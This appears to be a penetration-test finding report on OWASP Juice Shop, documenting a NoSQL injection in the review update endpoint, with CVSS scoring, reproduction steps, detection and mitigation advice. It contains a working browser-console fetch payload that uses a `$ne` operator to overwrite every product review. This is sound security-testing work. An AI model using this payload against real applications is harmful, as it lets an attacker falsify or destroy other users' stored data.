---
id: JS-A05-003
title: NoSQL injection overwrites all product reviews
source: juice-shop
target: "Juice Shop v20.2.0 / PATCH /rest/products/reviews"
owasp: A05
cwe: CWE-943
severity: medium
cvss_vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N"
cvss_score: 6.5
tester: Alper
tools: Browser, DevTools
date: 2026-12-01
status: confirmed
evidence:
  - evidence/juice-shop/JS-A05-003-1.png
  - evidence/juice-shop/JS-A05-003-2.png
  - evidence/juice-shop/JS-A05-003-3.png
---

## Summary
The review update request accepts a query operator in the `id` field. A logged-in user can overwrite every product
review with one request, including reviews written by other users.

## Attack concept
NoSQL injection happens when an application places user input directly into a database query object. Instead of a
plain value, the attacker sends an operator such as `$ne` ("not equal"). The query then matches far more records
than the developer intended.

## Steps to reproduce
1. Start Juice Shop locally (`docker compose up -d`), open http://127.0.0.1:3000 and log in.
2. Open the reviews of "Apple Juice (1000ml)" and note the original texts.
3. Open DevTools → Console and send the request below. It uses the session token of the logged-in user.
4. Open the same reviews again.

```js
fetch('/rest/products/reviews', {
  method: 'PATCH',
  headers: {
    'Content-Type': 'application/json',
    Authorization: 'Bearer ' + localStorage.getItem('token')
  },
  body: JSON.stringify({ id: { $ne: -1 }, message: 'changed by NoSQL injection' })
}).then(r => r.json()).then(console.log)
```

The response reports `modified: 29`. Without a valid session the same request is answered with `401`.

## Evidence
The first screenshot shows the original state. It was taken on a second, freshly started instance of the same
Juice Shop version, because the tested instance had already been changed.

![Original reviews on a fresh instance](../../evidence/juice-shop/JS-A05-003-1.png)

![Request in the console and the response with modified 29](../../evidence/juice-shop/JS-A05-003-2.png)

![Reviews of two different authors after the request](../../evidence/juice-shop/JS-A05-003-3.png)

## Impact
Any registered user can destroy or falsify all reviews in the shop, which damages the integrity of the data and the
trust of customers (`I:H`). An account is required (`PR:L`). No additional confidential data and no effect on
availability were assessed (`C:N/A:N`).

## Detection
During testing, replace identifier values with objects such as `{"$ne": -1}` and check how many records change. In
production, validate request bodies and alert when one update changes many records.

## Mitigation
Accept only a string as `id` and reject objects through schema validation. Update exactly one record, and check on
the server that the review belongs to the logged-in user.

## References
- OWASP Top 10:2025 – A05 Injection
- CWE-943: Improper Neutralization of Special Elements in Data Query Logic
- MITRE ATT&CK T1190 Exploit Public-Facing Application (tactic: Initial Access): https://attack.mitre.org/techniques/T1190/
- MITRE ATT&CK T1565.001 Stored Data Manipulation (tactic: Impact): https://attack.mitre.org/techniques/T1565/001/
- OWASP Web Security Testing Guide, Testing for NoSQL Injection
